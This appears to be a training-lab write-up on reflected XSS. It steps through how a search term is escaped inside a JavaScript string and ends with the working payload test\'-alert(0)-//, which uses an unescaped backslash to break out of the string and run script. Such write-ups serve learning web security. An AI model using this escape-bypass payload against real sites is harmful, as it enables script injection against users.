## Lab: Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped

### Steps in Search Bar
1. `test'payload` maps to:
```js
    var searchTerms = 'test\'payload';
```
Notice `'` is escaped with `\`.

2. `test\payload` maps to:
```js
    var searchTerms = 'test\payload';
```
Notice that `\` is not escaped.

3. `test\'-alert(0)-` maps to:
```js
var searchTerms = 'test\\'-alert(0)-';
```
Notice that string is not terminated at the end, which causes syntax error. `-` is used a delimiter.

4. `test\'-alert(0)-//` maps to:
```js
    var searchTerms = 'test\\'-alert(0)-//';
```
Since `/` is not escaped neither, the `//` is used to comment the rest of the line.
![alt text](image-2.png)
![alt text](image-3.png)